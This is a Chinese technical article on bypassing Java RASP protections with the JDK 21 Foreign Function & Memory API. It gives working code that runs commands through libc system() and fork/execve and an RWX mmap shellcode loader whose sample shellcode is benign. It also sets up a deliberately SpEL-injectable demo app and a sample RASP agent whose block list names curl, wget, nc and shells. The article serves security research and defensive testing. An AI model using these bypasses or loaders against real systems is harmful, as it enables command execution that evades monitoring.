---
title: "FFM API之RASP绕过"
slug: pylcwfpyxhl35cdc
doc_id: 271106173
category: "运行时安全"
path: "运行时安全 / RASP / 攻"
created: 2026-05-24 06:02
updated: 2026-06-08 11:33
words: 22701
yuque: https://www.yuque.com/jiangyueshi-xoot8/eptvim/pylcwfpyxhl35cdc
---
# 引言
Java 命令执行的攻防对抗持续了十余年。从反序列化到 JNDI 注入，再到各类表达式注入，攻防双方围绕 `<font style="background-color:rgba(0, 0, 0, 0.06);">Runtime.exec()</font>` 和 `<font style="background-color:rgba(0, 0, 0, 0.06);">ProcessBuilder</font>` 这两个入口反复博弈。防守侧的 RASP 产品几乎都将这两个类的关键方法作为核心 Hook 点，配合进程行为审计，构建起了一道看似严密的命令执行防线。

JDK 21 引入了 Foreign Function & Memory API（JEP 442，Third Preview），设计初衷是替代 JNI，为 Java 提供高性能本地互操作能力。但从安全角度看，这套 API 开辟了一条不经过传统 Java API 层的原生代码执行通道——通过 FFM API 直接调用 glibc 的 `<font style="background-color:rgba(0, 0, 0, 0.06);">system()</font>` 函数执行命令，整个路径完全不触及 `<font style="background-color:rgba(0, 0, 0, 0.06);">Runtime</font>` 或 `<font style="background-color:rgba(0, 0, 0, 0.06);">ProcessBuilder</font>`，基于 Java 字节码插桩的 RASP 产品对此无感知。

更进一步，利用 `<font style="background-color:rgba(0, 0, 0, 0.06);">mmap()</font>` 分配带有执行权限的内存区域并加载 Shellcode，可以在 JVM 进程空间内直接执行机器码，不产生任何子进程，对主机入侵检测体系构成结构性挑战。



# FFM API原理
FFM API 由 `<font style="background-color:rgba(0, 0, 0, 0.06);">java.lang.foreign</font>` 包提供，核心组件如下：

| 核心类/接口 | 职责 | 攻击相关性 |
| :---: | :---: | :---: |
| `<font style="background-color:rgba(0, 0, 0, 0.06);">Linker</font>` | Java 与本地代码的桥梁，提供 downcall（Java→Native）和 upcall（Native→Java）能力 | 核心入口，通过 `<font style="background-color:rgba(0, 0, 0, 0.06);">nativeLinker()</font>` 获取 |
| `<font style="background-color:rgba(0, 0, 0, 0.06);">SymbolLookup</font>` | 在已加载的共享库中查找函数符号地址 | 定位 `<font style="background-color:rgba(0, 0, 0, 0.06);">system()</font>`、`<font style="background-color:rgba(0, 0, 0, 0.06);">mmap()</font>`等 libc 函数 |
| `<font style="background-color:rgba(0, 0, 0, 0.06);">FunctionDescriptor</font>` | 描述本地函数的参数和返回值类型 | 必须与目标 C 函数签名严格匹配 |
| `<font style="background-color:rgba(0, 0, 0, 0.06);">MemorySegment</font>` | 表示一段连续的内存区域（堆内或堆外） | 传递字符串参数、写入 Shellcode |
| `<font style="background-color:rgba(0, 0, 0, 0.06);">Arena</font>` | 管理 `<font style="background-color:rgba(0, 0, 0, 0.06);">MemorySegment</font>` 的生命周期 | 控制分配的内存何时释放 |
| `<font style="background-color:rgba(0, 0, 0, 0.06);">ValueLayout</font>` | 定义基本数据类型的内存布局 | 构造 `<font style="background-color:rgba(0, 0, 0, 0.06);">FunctionDescriptor</font>`时使用 |


## 调用流程
调用一个本地函数分四步：

1. 获取 Linker — `<font style="background-color:rgba(0, 0, 0, 0.06);">Linker.nativeLinker()</font>` 获取当前平台链接器
2. 查找符号 — `<font style="background-color:rgba(0, 0, 0, 0.06);">SymbolLookup</font>` 在已加载的库中查找目标函数地址
3. 创建 MethodHandle — `<font style="background-color:rgba(0, 0, 0, 0.06);">downcallHandle(地址, FunctionDescriptor)</font>` 得到可调用句柄
4. 分配参数并调用 — `<font style="background-color:rgba(0, 0, 0, 0.06);">Arena</font>` 分配堆外内存存放 C 字符串等参数，`<font style="background-color:rgba(0, 0, 0, 0.06);">invoke()</font>` 执行

## 与JNI的差异
理解这个差异是理解 RASP 绕过的前提：

| 对比维度 | JNI | FFM API |
| :---: | :---: | :---: |
| 开发方式 | 需编写 C/C++ 代码，编译 .so/.dll | 纯 Java 代码，无需本地编译 |
| 部署依赖 | 需要 .so 文件落盘 | 无额外文件，直接调用系统已加载的库 |
| 安全审计 | 较容易识别（`<font style="background-color:rgba(0, 0, 0, 0.06);">System.loadLibrary()</font>`调用、文件落盘） | 纯 Java 调用，不触发文件系统操作 |
| RASP 可见性 | 可 Hook `<font style="background-color:rgba(0, 0, 0, 0.06);">System.loadLibrary()</font>` | 不经过任何已知 Hook 点 |


FFM API 的本质是在 JVM 进程内部，通过 `<font style="background-color:rgba(0, 0, 0, 0.06);">MethodHandle</font>` 机制直接发起 Native 函数调用。调用路径为 `<font style="background-color:rgba(0, 0, 0, 0.06);">downcallHandle → JVM adapter stub → libffi → 目标 C 函数</font>`，完全绕过 `<font style="background-color:rgba(0, 0, 0, 0.06);">java.lang.Runtime</font>` 和 `<font style="background-color:rgba(0, 0, 0, 0.06);">java.lang.ProcessBuilder</font>` 的代码路径。



# 环境部署
## 搭建漏洞环境
JDK版本为21

构建一个存在 SpEL 表达式注入漏洞的 Spring Boot 应用。这个漏洞模式在实际项目中不罕见——开发者将用户输入直接拼入 SpEL 表达式求值。

### 项目结构
pom.xml

```plain
    <dependencies>
        <dependency>
            <groupId>org.springframework.boot</groupId>
            <artifactId>spring-boot-starter-web</artifactId>
            <version>3.2.5</version>
        </dependency>
    </dependencies>
    <build>
        <plugins>
            <plugin>
                <groupId>org.springframework.boot</groupId>
                <artifactId>spring-boot-maven-plugin</artifactId>
            </plugin>
            <plugin>
                <groupId>org.apache.maven.plugins</groupId>
                <artifactId>maven-compiler-plugin</artifactId>
                <version>3.11.0</version>
                <configuration>
                    <source>21</source>
                    <target>21</target>
                    <release>21</release>
                    <compilerArgs>
                        <arg>--enable-preview</arg>
                    </compilerArgs>
                </configuration>
            </plugin>
        </plugins>
    </build>
```

VulnApplication.java：

```plain
import org.springframework.boot.SpringApplication;
import org.springframework.boot.autoconfigure.SpringBootApplication;

@SpringBootApplication
public class VulnApplication {
    public static void main(String[] args) {
        SpringApplication.run(VulnApplication.class, args);
    }
}

```

VulnController.java（漏洞接口）：

```plain
package moon5.fun;

import org.springframework.expression.ExpressionParser;
import org.springframework.expression.spel.standard.SpelExpressionParser;
import org.springframework.web.bind.annotation.GetMapping;
import org.springframework.web.bind.annotation.RequestParam;
import org.springframework.web.bind.annotation.RestController;

@RestController
public class VulnController {

    private final ExpressionParser parser = new SpelExpressionParser();

    /**
     * 漏洞接口：直接对用户输入进行 SpEL 求值
     * 正常用法：GET /calc?expr=1+1  →  返回 "Result: 2"
     */
    @GetMapping("/calc")
    public String calc(@RequestParam("expr") String expr) {
        try {
            Object result = parser.parseExpression(expr).getValue();
            return "Result: " + result;
        } catch (Exception e) {
            return "Error: " + e.getMessage();
        }
    }
}

```

### 编译运行
添加一个AppLication

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780542174969-793b5923-ed32-4b54-97e6-033b85598c0e.png)

编译打包

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780542488381-4dfb345e-1332-42c8-b10b-74df91fb2a63.png)

运行jar包，必须添加--enable-preview 以启用 FFM API 预览特性

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780542634945-59f7e365-26e0-41de-9dd2-f70177f91c41.png)

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780542718983-92723674-6e3e-4643-b043-233afd478afb.png)

测试，正常

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780542941422-2ce0ced7-ca39-4840-8549-7a7a5bbda737.png)



# FFM API利用方式及原理
以完整的代码实现开始介绍FFM API的利用和绕过原理

## FFM API 直调libc执行系统命令
### 代码实现
```plain
package moon5.fun;

import java.lang.foreign.*;
import java.lang.invoke.MethodHandle;

public class FfmSystemExec {

    public static void main(String[] args) throws Throwable {
        //通过nativeLinker方法获取连接器Linker，Linker是Java与本地代码之间的桥梁
        Linker linker = Linker.nativeLinker();

        //通过SymbolLookup找到system函数的内存地址，并存放到MemorySegment中
        SymbolLookup defaultLookup = linker.defaultLookup();
        MemorySegment systemAddr = defaultLookup.find("system")
                .orElseThrow(() -> new RuntimeException("找不到 system() 函数符号"));

        /*
        * 定义函数描述符和句柄
        * 在FFM API中，调用MethodHandle和直接调用本地C函数是一样的，不需要写任何封装代码
        * */
        MethodHandle systemHandle = linker.downcallHandle(
                systemAddr,
                FunctionDescriptor.of(
                        //返回值类型：int
                        ValueLayout.JAVA_INT,
                        //参数类型：字符串指针
                        ValueLayout.ADDRESS  
                )
        );

        /*
        * 创建一个Arena内存池，将Java的String转换成C语言的const char*，并分配在堆外内存中
        * 调用system方法
        * */
        try (Arena arena = Arena.ofConfined()) {
            MemorySegment cmdStr = arena.allocateUtf8String("id && whoami");

            System.out.println("[*] 通过 FFM API 调用 libc system()...");
            int exitCode = (int) systemHandle.invoke(cmdStr);
            System.out.println("[*] system() 返回值: " + exitCode);
        }
    }
}

```

```plain
java --enable-preview --source 21 .\FfmSystemExec.java
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780544328351-6be6d284-d97d-4116-9619-8cf499abb843.png) 

通过JVM adapter stub直接跳转到libc system 的机器码入口，整个过程中没有任何代码涉及 `java.lang.Runtime`、`java.lang.ProcessBuilder` 或 `java.lang.ProcessImpl`。 从 JVM 角度看，这只是一次 `MethodHandle.invoke()` 调用。从操作系统角度看，`system()` 内部的 `fork()+execve()` 由 libc 发起，完全在 Java 字节码插桩的感知范围之外。

:::info
**adapter stub** 是 HotSpot 生成的一小段机器码，用来在解释器、JIT 编译代码、native/runtime 之间转换调用约定，使它们可以互相调用。

:::



## fork + execve 精细控制
`system()` 内部通过 `/bin/sh -c` 执行命令，进程树中会出现 `sh` 进程，可能被 EDR 捕获。直接调用 `fork()+execve()` 可以避免中间 shell 进程

**fork() + execve() **是 Unix/Linux 里创建新程序进程的经典方式：先复制当前进程，再把子进程替换成另一个程序。

```plain
 pid_t pid = fork();                                                                                                          
                                                                                                                               
  if (pid == 0) {                                                                                                              
      // 子进程                                                                                                                
      execve("/bin/ls", argv, envp);                                                                                           
  } else {                                                                                                                     
      // 父进程                                                                                                                
      waitpid(pid, NULL, 0);                                                                                                   
  } 
```

Java实现：

```plain
package moon5.fun;

import java.lang.foreign.*;
import java.lang.invoke.MethodHandle;

public class FfmForkExecve {
    public static void stealthExec(String program, String... argv) throws Throwable {
        Linker linker = Linker.nativeLinker();
        SymbolLookup lookup = linker.defaultLookup();

        MethodHandle fork = linker.downcallHandle(
                lookup.find("fork").orElseThrow(),
                FunctionDescriptor.of(ValueLayout.JAVA_INT)
        );

        MethodHandle execve = linker.downcallHandle(
                lookup.find("execve").orElseThrow(),
                FunctionDescriptor.of(
                        ValueLayout.JAVA_INT,
                        ValueLayout.ADDRESS,
                        ValueLayout.ADDRESS,
                        ValueLayout.ADDRESS
                )
        );

        MethodHandle waitpid = linker.downcallHandle(
                lookup.find("waitpid").orElseThrow(),
                FunctionDescriptor.of(
                        ValueLayout.JAVA_INT,
                        ValueLayout.JAVA_INT,
                        ValueLayout.ADDRESS,
                        ValueLayout.JAVA_INT
                )
        );

        try (Arena arena = Arena.ofConfined()) {
            //Fork前准备好所有数据
            MemorySegment pathSeg = arena.allocateUtf8String(program);
            // argv 数组: [program, arg1, ..., NULL]
            // 每个指针 8 字节 (x86_64)，手动计算总大小
            // 构造argv数组，分配一段native内存，存放多个地址
            int ptrCount = argv.length + 2;
            long ptrSize = ValueLayout.ADDRESS.byteSize();
            MemorySegment argvArray = arena.allocate(ptrSize * ptrCount, ptrSize);
            argvArray.setAtIndex(ValueLayout.ADDRESS, 0, pathSeg);
            //每个Java字符串都会被转换成C字符串，然后将地址写进argvArray
            for (int i = 0; i < argv.length; i++) {
                argvArray.setAtIndex(ValueLayout.ADDRESS, i + 1, arena.allocateUtf8String(argv[i]));
            }
            // 设置argvArray数组最后一位为NULL，否则execve不知道在哪结束
            argvArray.setAtIndex(ValueLayout.ADDRESS, argv.length + 1, MemorySegment.NULL);

            //刷新缓冲区
            System.out.flush();
            //执行Fork，获取父进程pid
            int pid = (int) fork.invoke();
            if (pid == 0) {

                execve.invoke(pathSeg, argvArray, MemorySegment.NULL);
                //使用特殊的halt，防止死锁
                Runtime.getRuntime().halt(1);

            } else if (pid > 0) {
                //分配了一个native int，用来接收 waitpid() 写入的子进程状态
                MemorySegment status = arena.allocate(
                        ValueLayout.JAVA_INT.byteSize(),
                        ValueLayout.JAVA_INT.byteAlignment());
                //等价于waitpid(pid, &status, 0),父进程等待子进程结束
                System.out.println("[*] 父进程正在等待子进程 (PID: " + pid + ") ...");
                waitpid.invoke(pid, status, 0);
                System.out.println("[*] 子进程退出，状态码: "
                        + status.get(ValueLayout.JAVA_INT, 0));
            } else  {
                System.out.println("Fork 失败");
            }
        }
    }

    public static void main(String[] args) throws Throwable {
        System.out.println("[*] 通过 fork+execve 执行 id ...");
        stealthExec("/usr/bin/id");
    }
}

```

要注意Java 虚拟机是一个高度多线程的环境（即使你只写了一个 main，后台也有 GC 线程、JIT 编译线程、信号处理线程等）。

+ **Linux 的 ****fork()**** 特性**：当一个多线程程序调用 fork() 时，子进程只会继承**调用 fork 的那个线程**，其他所有线程（GC、JIT 等）在子进程中都会瞬间消失。
+ **锁的噩梦**：如果在 fork() 发生的那一刻，父进程的某个后台线程（比如正在进行垃圾回收的线程）正好持有一个内部锁（例如内存分配锁或 System.out 的 IO 锁），那么在子进程中，**这个锁将永远处于“被占用”状态**，因为那个持有锁的线程在子进程里根本不存在。
+ **结果**：你的子进程在调用 arena.allocateUtf8String 或 System.out.println 时，会因为尝试获取一个永远无法释放的锁而**永久死锁**。

当子进程死锁后，它既不会执行 execve，也不会退出。而父进程还在等待子进程结束。**父子进程互相等待，程序彻底卡死。**

所以我们需要再fork之前完成所有的内存分配，而子进程只直接调用execve，并且子进程中不能使用System.out![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780561747911-7f5d811c-6358-46d7-a29d-9576609334ee.png)



## strace验证执行链差异
代码层面分析了调用链差异，但最有说服力的是从内核系统调用层面直接观测。通过 `strace` 跟踪两种命令执行方式的系统调用序列，可以直观看到路径差异。



### 传统Runtime.exec的strace输出
```plain
public class TraditionalExec {
     public static void main(String[] args) throws Exception {
         System.out.println("[*] 调用 Runtime.exec()...");
         Process p = Runtime.getRuntime().exec(new String[]{"/usr/bin/id"});
         p.getInputStream().transferTo(System.out);
         p.waitFor();
     }
 }
```

编译并用 strace 跟踪（`-f` 跟踪子进程，`-e trace=process` 只显示进程相关的系统调用）：

```plain
javac TraditionalExec.java
strace -f -e trace=clone,clone3,execve -o trace_traditional.txt \
    java TraditionalExec
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780562087540-4f270c91-baff-43a3-a6a2-0a4f9fd57704.png)这就是 `ProcessImpl.forkAndExec()` 的底层实现 — 它用 `clone3(CLONE_VFORK)` 创建子进程，然后子进程立刻调用 `execve` 替换为目标程序。

>  `clone3(CLONE_VFORK)` 是由 `ProcessImpl.forkAndExec() (Windows中是create方法)` 这个 JNI 方法发起的，而 `forkAndExec()` 的 Java 层调用入口是 `ProcessBuilder.start()` → `ProcessImpl.<init>`。RASP 在 Java 字节码层面对这些类做了插桩，所以在 `clone3` 发生之前就已经拦截了。
>



### FFM API方式的strace输出
```plain
javac --enable-preview --source 21 FfmSystemExec.java
strace -f -e trace=clone,clone3,execve -o trace_ffm.txt \
    java --enable-preview FfmSystemExec
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780563039172-d443b400-fe21-46de-8a03-47ebf5acdcac.png)

```plain
 grep -E "clone|execve" trace_ffm.txt | grep -v "java" | tail -10
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780563207122-4a8cc962-035f-4f66-8d79-8c47d3d4c273.png)

| **<font style="color:rgb(86, 83, 78);">维度</font>** | **<font style="color:rgb(86, 83, 78);">传统 Runtime.exec()</font>** | **<font style="color:rgb(86, 83, 78);">FFM API system()</font>** |
| :---: | :---: | :---: |
| <font style="color:rgb(86, 83, 78);">clone3 发起者</font> | `<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">ProcessImpl.forkAndExec()</font>`<font style="color:rgb(86, 83, 78);"> </font><font style="color:rgb(86, 83, 78);">(JNI)</font> | <font style="color:rgb(86, 83, 78);">libc</font><font style="color:rgb(86, 83, 78);"> </font>`<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">system()</font>`<font style="color:rgb(86, 83, 78);"> </font><font style="color:rgb(86, 83, 78);">(Native)</font> |
| <font style="color:rgb(86, 83, 78);">clone3 标志</font> | `<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">CLONE_VM|CLONE_VFORK</font>` | `<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">CLONE_VM|CLONE_VFORK</font>`<font style="color:rgb(86, 83, 78);">（相同）</font> |
| <font style="color:rgb(86, 83, 78);">execve 目标</font> | <font style="color:rgb(86, 83, 78);">直接</font><font style="color:rgb(86, 83, 78);"> </font>`<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">/usr/bin/id</font>` | <font style="color:rgb(86, 83, 78);">先</font><font style="color:rgb(86, 83, 78);"> </font>`<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">/bin/sh</font>`<font style="color:rgb(86, 83, 78);">，再由 sh 派生</font><font style="color:rgb(86, 83, 78);"> </font>`<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">id</font>`<font style="color:rgb(86, 83, 78);">、</font>`<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">whoami</font>` |
| <font style="color:rgb(86, 83, 78);">进程链</font> | `<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">java → id</font>`<font style="color:rgb(86, 83, 78);">（2层）</font> | `<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">java → sh → id / whoami</font>`<font style="color:rgb(86, 83, 78);">（3层）</font> |
| <font style="color:rgb(86, 83, 78);">Java 层入口</font> | `<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">ProcessBuilder.start()</font>`<font style="color:rgb(86, 83, 78);"> </font><font style="color:rgb(86, 83, 78);">→</font><font style="color:rgb(86, 83, 78);"> </font>`<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">ProcessImpl</font>` | `<font style="color:rgb(86, 83, 78);background-color:rgb(244, 243, 240);">MethodHandle.invoke()</font>`<font style="color:rgb(86, 83, 78);"> </font><font style="color:rgb(86, 83, 78);">→ 无 Java 类参与</font> |


**<font style="color:rgb(86, 83, 78);">也可以自己尝试利用jstack或者idea在调用栈层面去分析这两之间的区别</font>**

**<font style="color:rgb(86, 83, 78);"></font>**

## <font style="color:rgb(86, 83, 78);">RASP绕过对比验证</font>
#### Agent实现
strace证明了系统调用层的差异，本节进一步通过编写轻量级 RASP Agent 来验证 Java 层的防护效果。

这个Agent通过字节码插桩的形式拦截所有通过ProcessBuilder发起的命令执行，通过Byte Buddy来实现

```plain
<dependencies>                                                                                                               
      <dependency>                                                                                                             
          <groupId>net.bytebuddy</groupId>                                                                                     
          <artifactId>byte-buddy</artifactId>                                                                                  
          <version>1.17.5</version>                                                                                            
      </dependency>                                                                                                            
                                                                                                                               
      <dependency>                                                                                                             
          <groupId>net.bytebuddy</groupId>                                                                                     
          <artifactId>byte-buddy-agent</artifactId>                                                                            
          <version>1.17.5</version>                                                                                            
      </dependency>                                                                                                            
  </dependencies>
```

通过拦截ProcessImpl来实现，Runtime.exec和ProcessBuilder.start最终都会执行到这里

```plain
package moon5.fun.agent.Bytebuddy;

import net.bytebuddy.agent.builder.AgentBuilder;
import net.bytebuddy.asm.Advice;
import net.bytebuddy.matcher.ElementMatchers;

import java.lang.instrument.Instrumentation;
import java.util.Arrays;
import java.util.Locale;

public class RaspAgent {

    public static void premain(String agentArgs, Instrumentation inst) {
        System.err.println("[RASP] premain loaded");
        install(inst);
    }

    public static void agentmain(String agentArgs, Instrumentation inst) {
        System.err.println("[RASP] agentmain loaded");
        install(inst);
    }

    private static void install(Instrumentation inst) {
        new AgentBuilder.Default()
                .ignore(ElementMatchers.none())
                .with(AgentBuilder.RedefinitionStrategy.RETRANSFORMATION)
                .with(AgentBuilder.Listener.StreamWriting.toSystemError().withTransformationsOnly())
                .type(ElementMatchers.named("java.lang.ProcessImpl"))
                .transform((builder, typeDescription, classLoader, module, protectionDomain) ->
                        builder.visit(Advice.to(ProcessImplStartAdvice.class)
                                .on(ElementMatchers.named("start"))))
                .installOn(inst);

        System.err.println("[RASP] ProcessImpl hook installed");
    }

    public static class ProcessImplStartAdvice {

        @Advice.OnMethodEnter
        public static void enter(@Advice.Argument(0) String[] cmdarray) {
            String command = Arrays.toString(cmdarray);
            String lower = command.toLowerCase(Locale.ROOT);

            System.err.println("[RASP] ProcessImpl.start(): " + command);

            if (lower.contains("cmd")
                    || lower.contains("powershell")
                    || lower.contains("bash")
                    || lower.contains("sh")
                    || lower.contains("whoami")
                    || lower.contains("id")
                    || lower.contains("curl")
                    || lower.contains("wget")
                    || lower.contains("nc")
                    || lower.contains("netcat")) {
                throw new SecurityException("[RASP] blocked process command: " + command);
            }
        }
    }
}
```

打包成Agent.jar，注意MF文件要正确

当然，你也可以通过SecurityManager来实现拦截，不过sm在jdk17+标记为`@Deprecated(forRemoval=true)`，JDK 18+ 需要显式添加 `-Djava.security.manager=allow` 才能使用。

```plain
import java.lang.instrument.Instrumentation;

 public class SimpleRasp {
 
     @SuppressWarnings("removal")
     public static void premain(String agentArgs, Instrumentation inst) {
         System.out.println("[RASP] 命令执行防护已加载");
 
         System.setSecurityManager(new SecurityManager() {
             @Override
             public void checkExec(String cmd) {
                 String caller = Thread.currentThread().getStackTrace()[3].getClassName();
                 System.out.println("[RASP] *** 拦截命令执行 ***");
                 System.out.println("[RASP]   命令: " + cmd);
                 System.out.println("[RASP]   调用者: " + caller);
                 throw new SecurityException("[RASP] 命令执行已阻止: " + cmd);
             }
 
             @Override
             public void checkPermission(java.security.Permission perm) { }
             @Override
             public void checkPermission(java.security.Permission perm, Object ctx) { }
         });
     }
 }
```

#### 对比测试程序
```plain
import java.lang.foreign.*;
import java.lang.invoke.MethodHandle;

public class RaspBypassTest {

    public static void main(String[] args) throws Throwable {

        System.out.println("===== 测试1: Runtime.exec() =====");
        try {
            Process p = Runtime.getRuntime().exec(new String[]{"/usr/bin/id"});
            p.getInputStream().transferTo(System.out);
            p.waitFor();
            System.out.println("[+] Runtime.exec() 执行成功");
        } catch (SecurityException e) {
            System.out.println("[-] 被 RASP 拦截: " + e.getMessage());
        }

        System.out.println();

        System.out.println("===== 测试2: ProcessBuilder =====");
        try {
            Process p = new ProcessBuilder("/usr/bin/id").start();
            p.getInputStream().transferTo(System.out);
            p.waitFor();
            System.out.println("[+] ProcessBuilder 执行成功");
        } catch (SecurityException e) {
            System.out.println("[-] 被 RASP 拦截: " + e.getMessage());
        }

        System.out.println();

        System.out.println("===== 测试3: FFM API system() =====");
        try {
            Linker linker = Linker.nativeLinker();
            SymbolLookup lookup = linker.defaultLookup();
            MemorySegment systemAddr = lookup.find("system").orElseThrow();
            MethodHandle systemHandle = linker.downcallHandle(
                    systemAddr,
                    FunctionDescriptor.of(ValueLayout.JAVA_INT, ValueLayout.ADDRESS)
            );
            try (Arena arena = Arena.ofConfined()) {
                MemorySegment cmd = arena.allocateUtf8String("id");
                int ret = (int) systemHandle.invoke(cmd);
                System.out.println("[+] FFM API system() 执行成功，返回值: " + ret);
            }
        } catch (SecurityException e) {
            System.out.println("[-] 被 RASP 拦截: " + e.getMessage());
        }
    }
}
```

#### 验证
编译测试程序

```plain
javac.exe --enable-preview --source 21 .\RaspBypassTest.java
```

挂载Rasp Agent运行

```plain
java --enable-preview -javaagent:moon5\fun\agent.jar -cp . moon5.fun.RaspBypassTest
```

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780574848127-a9ae010b-84ef-4677-9d70-5415462c6f51.png)

## shellcode内存加载与执行
`system()` 虽然绕过了 Java 层 RASP，但内部仍会 fork 子进程，主机 EDR 可以捕获进程创建事件。本节更进一步——用 FFM API 调用 `mmap()` 分配可执行内存，直接在 JVM 进程内执行 Shellcode，不产生任何子进程。

mmap就是内存映射，通常指将一个文件或者设备的一段内容映射到进程的虚拟内存地址空间里



我们可以通过FFM API调用mmap，以 `PROT_READ|PROT_WRITE|PROT_EXEC` (0x7) 权限分配内存 ，将 Shellcode 字节写入该内存，最后将内存地址作为函数指针，通过 `downcallHandle()` 包装为 `MethodHandle` 并调用 



### shellcode说明
使用一段无害的 x86_64 Linux Shellcode，功能是调用 `write(1, "FFM_PWN\n", 8)` 向标准输出打印字符串后正常返回。

 

手写汇编对照：

 

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780628535188-f9c036cf-0786-4643-953f-54f9245241dd.png)

 

编译后的机器码字节序列：

 

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780628547598-6c857373-3f99-4d60-a310-8f5333eaf8f8.png)

 

> RIP 偏移量计算：`lea rsi, [rip+0x08]` 中的 0x08 是从下一条指令（`mov edx`）到字符串数据的距离。`lea` 指令执行时 RIP 指向下一条指令（偏移17），字符串起始于偏移25，差值 = 25 - 17 = 8 = 0x08。这里务必算准，偏移错误会导致 Segmentation Fault。
>

 

如果需要自行验证，可以用 `ndisasm` 反汇编确认：

 

```plain
# 将 Java byte 数组中的字节写入文件
 printf '\xB8\x01\x00\x00\x00\xBF\x01\x00\x00\x00\x48\x8D\x35\x08\x00\x00\x00\xBA\x08\x00\x00\x00\x0F\x05\xC3\x46\x46\x4D\x5F\x50\x57\x4E\x0A' > /tmp/sc.bin
 
 # 反汇编验证
 ndisasm -b 64 /tmp/sc.bin
```

 

 `[rel 0x19]` 就是绝对地址 0x19 = 25，正是字符串 "FFM_PWN\n" 的起始位置，验证通过。

 

### 代码实现
```plain
import java.lang.foreign.*;
 import java.lang.invoke.MethodHandle;
 
 /**
  * FFM API Shellcode 加载器
  * 通过 mmap 分配 RWX 内存，写入 shellcode 并执行
  */
 public class FfmShellcodeLoader {
 
     public static void main(String[] args) throws Throwable {
         Linker linker = Linker.nativeLinker();
         SymbolLookup lookup = linker.defaultLookup();
 
         // ===== 获取 mmap / munmap 函数句柄 =====
 
         // void *mmap(void *addr, size_t length, int prot,
         //            int flags, int fd, off_t offset)
         MethodHandle mmap = linker.downcallHandle(
                 lookup.find("mmap").orElseThrow(),
                 FunctionDescriptor.of(
                         ValueLayout.ADDRESS,        // 返回值: void*
                         ValueLayout.ADDRESS,        // addr
                         ValueLayout.JAVA_LONG,      // length (size_t)
                         ValueLayout.JAVA_INT,       // prot
                         ValueLayout.JAVA_INT,       // flags
                         ValueLayout.JAVA_INT,       // fd
                         ValueLayout.JAVA_LONG       // offset (off_t)
                 )
         );
 
         // int munmap(void *addr, size_t length)
         MethodHandle munmap = linker.downcallHandle(
                 lookup.find("munmap").orElseThrow(),
                 FunctionDescriptor.of(
                         ValueLayout.JAVA_INT,
                         ValueLayout.ADDRESS,
                         ValueLayout.JAVA_LONG
                 )
         );
 
         // ===== 定义 shellcode =====
         // x86_64 Linux: write(1, "FFM_PWN\n", 8) + ret
         byte[] shellcode = {
                 (byte)0xB8, 0x01, 0x00, 0x00, 0x00,                // mov eax, 1
                 (byte)0xBF, 0x01, 0x00, 0x00, 0x00,                // mov edi, 1
                 0x48, (byte)0x8D, 0x35, 0x08, 0x00, 0x00, 0x00,    // lea rsi, [rip+0x08]
                 (byte)0xBA, 0x08, 0x00, 0x00, 0x00,                // mov edx, 8
                 0x0F, 0x05,                                         // syscall
                 (byte)0xC3,                                         // ret
                 0x46, 0x46, 0x4D, 0x5F, 0x50, 0x57, 0x4E, 0x0A     // "FFM_PWN\n"
         };
 
         long pageSize = 4096;
 
         // Linux mmap 常量
         int PROT_READ  = 0x1;
         int PROT_WRITE = 0x2;
         int PROT_EXEC  = 0x4;
         int MAP_PRIVATE   = 0x02;
         int MAP_ANONYMOUS = 0x20;
 
         // ===== 分配 RWX 内存 =====
         MemorySegment execMem = ((MemorySegment) mmap.invoke(
                 MemorySegment.NULL,                         // addr: 由内核决定
                 pageSize,                                   // length: 一页
                 PROT_READ | PROT_WRITE | PROT_EXEC,         // prot: RWX (0x7)
                 MAP_PRIVATE | MAP_ANONYMOUS,                // flags: 0x22
                 -1,                                         // fd: 无文件映射
                 0L                                          // offset
         )).reinterpret(pageSize);
         // reinterpret() 将零长度返回段扩展为 pageSize，使其可读写
 
         System.out.println("[*] mmap 分配 RWX 内存成功");
         System.out.println("    地址: 0x" + Long.toHexString(execMem.address()));
         System.out.println("    大小: " + pageSize + " bytes");
         System.out.println("    权限: PROT_READ|PROT_WRITE|PROT_EXEC (0x7)");
 
         // ===== 写入 shellcode =====
         // copyFrom 将源 MemorySegment 的全部内容复制到目标
         execMem.copyFrom(MemorySegment.ofArray(shellcode));
         System.out.println("[*] Shellcode 写入完成，大小: " + shellcode.length + " bytes");
 
         // ===== 执行 shellcode =====
         // 将内存地址包装为 void(void) 函数指针并调用
         MethodHandle shellcodeFunc = linker.downcallHandle(
                 execMem,
                 FunctionDescriptor.ofVoid()
         );
 
         System.out.println("[*] 执行 Shellcode...");
         shellcodeFunc.invoke();
         System.out.println("[*] Shellcode 执行完毕，JVM 进程存活");
 
         // ===== 清理 =====
         int ret = (int) munmap.invoke(execMem, pageSize);
         System.out.println("[*] munmap 返回: " + ret + " (0=成功)");
     }
 }
```

编译运行

![](https://cdn.nlark.com/yuque/0/2026/png/56615711/1780628832374-015233cb-c43b-4aab-a3f9-2afabcf96287.png)



## SpEL场景下的FFM API利用
本节我们之间看代码实现吧，也没有什么技术原理可讲的

SpEL 支持通过 `T()` 操作符引用 Java 类型和静态方法，支持链式调用，我们可以通过使用 `popen()` + `fgets()` 组合来获得回显

